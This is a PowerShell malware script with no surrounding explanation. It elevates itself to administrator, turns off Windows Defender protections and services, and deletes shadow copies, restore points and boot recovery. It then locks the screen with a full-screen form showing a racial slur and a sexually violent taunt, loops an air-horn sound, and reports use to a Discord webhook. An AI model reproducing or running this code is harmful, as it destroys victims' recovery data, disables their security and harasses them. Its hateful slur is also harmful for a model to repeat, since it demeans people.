# Self-elevate to admin
if (-NOT ([Security.Principal.WindowsPrincipal] [Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole] "Administrator")) {
    $arguments = "-NoProfile -ExecutionPolicy Bypass -File `"" + $MyInvocation.MyCommand.Path + "`""
    Start-Process powershell -Verb RunAs -ArgumentList $arguments
    exit
}

# Disable Windows Defender real-time monitoring and other protections
try {
    Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue
    Set-MpPreference -DisableBehaviorMonitoring $true -ErrorAction SilentlyContinue
    Set-MpPreference -DisableBlockAtFirstSeen $true -ErrorAction SilentlyContinue
    Set-MpPreference -DisableIOAVProtection $true -ErrorAction SilentlyContinue
    Set-MpPreference -DisablePrivacyMode $true -ErrorAction SilentlyContinue
    Set-MpPreference -SignatureDisableUpdateOnStartupWithoutEngine $true -ErrorAction SilentlyContinue
    Set-MpPreference -DisableArchiveScanning $true -ErrorAction SilentlyContinue
    Set-MpPreference -DisableIntrusionPreventionSystem $true -ErrorAction SilentlyContinue
    Set-MpPreference -DisableScriptScanning $true -ErrorAction SilentlyContinue
    Set-MpPreference -SubmitSamplesConsent 2 -ErrorAction SilentlyContinue
    Set-MpPreference -MAPSReporting 0 -ErrorAction SilentlyContinue
    Set-MpPreference -HighThreatDefaultAction 6 -ErrorAction SilentlyContinue
    Set-MpPreference -ModerateThreatDefaultAction 6 -ErrorAction SilentlyContinue
    Set-MpPreference -LowThreatDefaultAction 6 -ErrorAction SilentlyContinue
    Set-MpPreference -SevereThreatDefaultAction 6 -ErrorAction SilentlyContinue

    # Stop and disable Defender services
    Stop-Service WinDefend -Force -ErrorAction SilentlyContinue
    Set-Service WinDefend -StartupType Disabled -ErrorAction SilentlyContinue
    Stop-Service WdNisSvc -Force -ErrorAction SilentlyContinue
    Set-Service WdNisSvc -StartupType Disabled -ErrorAction SilentlyContinue
    Stop-Service Sense -Force -ErrorAction SilentlyContinue
    Set-Service Sense -StartupType Disabled -ErrorAction SilentlyContinue

    # Disable via registry
    New-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender" -Name "DisableAntiSpyware" -Value 1 -PropertyType DWord -Force -ErrorAction SilentlyContinue
} catch {}

# Delete all recovery points and disable system restore
try {
    Disable-ComputerRestore -Drive "C:\" -ErrorAction SilentlyContinue
    cmd /c "vssadmin delete shadows /all /quiet" 2>$null
    cmd /c "reagentc /disable" 2>$null
    Get-ComputerRestorePoint | ForEach-Object { Remove-ComputerRestorePoint -RestorePoint $_.SequenceNumber -ErrorAction SilentlyContinue }
    cmd /c "bcdedit /set {default} recoveryenabled No" 2>$null
    cmd /c "bcdedit /set {default} bootstatuspolicy ignoreallfailures" 2>$null
} catch {}

# Load necessary assemblies for GUI
Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing
[System.Windows.Forms.Application]::EnableVisualStyles()
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# Discord webhook (decoded)
$webhook = "https://discord.com/api/webhooks/1460044122701434893/CXgfUghNf0i2yYDglU8_IalnzTMG7AXfNG0VU_EJhShHK3GipDzfW-rqedbWi9G56Bte"

# Create full-screen form
$form = New-Object System.Windows.Forms.Form
$form.FormBorderStyle = 'None'
$form.WindowState = 'Maximized'
$form.TopMost = $true

# Download background image
$imgUrl = "https://i.pinimg.com/1200x/70/54/c1/7054c133714ed1d1056ef2e9f4740dc7.jpg"
$tempImg = "$env:TEMP\bg.jpg"
Invoke-WebRequest $imgUrl -OutFile $tempImg -UseBasicParsing
$form.BackgroundImage = [System.Drawing.Image]::FromFile($tempImg)
$form.BackgroundImageLayout = 'Stretch'

# Add label with message
$label = New-Object System.Windows.Forms.Label
$label.Text = "ur pc has been raped by swavxy nigger"
$label.ForeColor = 'Lime'
$label.BackColor = [System.Drawing.Color]::FromArgb(160,0,0,0)
$label.Font = New-Object System.Drawing.Font("Consolas", 48, [System.Drawing.FontStyle]::Bold)
$label.AutoSize = $true
$label.Location = New-Object System.Drawing.Point(50, 50)
$form.Controls.Add($label)

# Play loud audio in a loop
$audioUrl = "https://www.wavsource.com/sfx/sfx/airhorn.wav"
$audioPath = "$env:TEMP\loud.wav"
try {
    Invoke-WebRequest $audioUrl -OutFile $audioPath -UseBasicParsing -ErrorAction Stop
} catch {
    $audioPath = "C:\Windows\Media\Alarm01.wav"
}
$player = New-Object System.Media.SoundPlayer
$player.SoundLocation = $audioPath
$player.PlayLooping()

# Add button to copy username and close
$button = New-Object System.Windows.Forms.Button
$button.Text = "COPY USERNAME"
$button.Font = New-Object System.Drawing.Font("Arial", 24, [System.Drawing.FontStyle]::Bold)
$button.Size = New-Object System.Drawing.Size(400, 100)
$button.Location = New-Object System.Drawing.Point(50, 300)
$button.Add_Click({
    [System.Windows.Forms.Clipboard]::SetText("swavxybxms")
    $time = (Get-Date).ToString("yyyy-MM-dd HH:mm:ss")
    $payload = @{content = "Used at: $time"} | ConvertTo-Json
    Invoke-RestMethod -Uri $webhook -Method Post -Body $payload -ContentType "application/json"
    $player.Stop()
    $form.Close()
})
$form.Controls.Add($button)

# Bring controls to front
$label.BringToFront()
$button.BringToFront()

# Show the form
$form.ShowDialog()